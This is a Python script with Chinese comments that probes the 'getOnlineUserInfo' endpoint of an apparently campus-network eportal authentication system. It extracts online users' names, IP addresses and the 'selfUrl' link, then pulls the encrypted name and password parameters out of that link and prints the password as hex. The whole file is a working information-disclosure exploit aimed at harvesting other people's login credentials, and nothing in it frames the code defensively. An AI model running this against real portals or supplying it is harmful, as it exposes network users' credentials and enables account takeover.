"""
getOnlineUserInfo 接口探测（兼容不同端口）

用法:
  python get_online_user_info.py             交互输入
  python get_online_user_info.py <IP>        指定 IP，默认端口 80
  python get_online_user_info.py <IP>:<port> 指定 IP 和端口
  python get_online_user_info.py <IP> <port> 指定 IP 和端口
"""

import requests
import sys
import json


def fetch_online_users(target: str, port: int = 80) -> list[dict]:
    """
    获取在线用户信息
    
    Args:
        target: 目标 IP 或域名
        port: 端口
        
    Returns:
        在线用户信息列表
    """
    url = f"http://{target}:{port}/eportal/InterFace.do"
    params = {
        "method": "getOnlineUserInfo",
        "userIndex": ""
    }
    print(f"[+] 发现 getOnlineUserInfo接口！")
    print(f"[*] 请求: http://{target}:{port}/eportal/InterFace.do?method=getOnlineUserInfo")
    
    try:
        resp = requests.get(url, params=params, timeout=10)
    except requests.exceptions.RequestException as e:
        print(f"[-] 请求失败: {e}")
        return []
    
    print(f"[*] HTTP {resp.status_code}")
    
    try:
        data = resp.json()
    except:
        print(f"[*] 原始响应:\n{resp.text}")
        return []
    
    if data.get("result") == "success" and "userIndex" in data:
        user_info = {
            "userIndex": data.get("userIndex"),
            "userName": data.get("userName", ""),
            "selfUrl": data.get("selfUrl", ""),
            "userIp": data.get("userIp", ""),
        }
        print(f"[+] 成功获取在线用户信息!")
        for k, v in user_info.items():
            if v:
                print(f"    {k}: {v}")
        return [user_info]
    elif "用户可能已下线" in str(data):
        print("[-] 当前没有在线用户")
        return []
    else:
        print(f"[*] 响应: {json.dumps(data, ensure_ascii=False, indent=2)}")
        return []


def extract_credentials_from_selfurl(self_url: str) -> dict:
    """提取加密凭据"""
    import urllib.parse
    if not self_url:
        return {}
    parsed = urllib.parse.urlparse(self_url)
    params = urllib.parse.parse_qs(parsed.query)
    return {
        "name_encrypted": params.get("name", [""])[0],
        "password_encrypted": params.get("password", [""])[0],
    }


def parse_target(raw: str) -> tuple[str, int]:
    """
    解析 IP:PORT 或 IP PORT 格式
    例如: 192.168.1.1:7890 → ("192.168.1.1", 7890)
          192.168.1.1 7890 → ("192.168.1.1", 7890)
          192.168.1.1      → ("192.168.1.1", 80)
    """
    raw = raw.strip()
    
    # IP:PORT 格式
    if ':' in raw:
        parts = raw.split(':')
        return parts[0], int(parts[1])
    
    # IP PORT 格式（空格分隔）
    parts = raw.split()
    if len(parts) >= 2:
        return parts[0], int(parts[1])
    
    return raw, 80


if __name__ == '__main__':
    # 支持多参数解析
    if len(sys.argv) >= 3:
        target, port = sys.argv[1], int(sys.argv[2])
    elif len(sys.argv) == 2:
        target, port = parse_target(sys.argv[1])
    else:
        raw = input("目标IP: ").strip()
        target, port = parse_target(raw)
    
    print(f"\n=== getOnlineUserInfo 接口探测 ===")
    users = fetch_online_users(target, port)
    
    if users:
        for u in users:
            creds = extract_credentials_from_selfurl(u.get("selfUrl", ""))
            if creds.get("password_encrypted"):
                print(f"\n[+] 发现加密凭据!")
                print(f"    password (hex): {creds['password_encrypted']}")
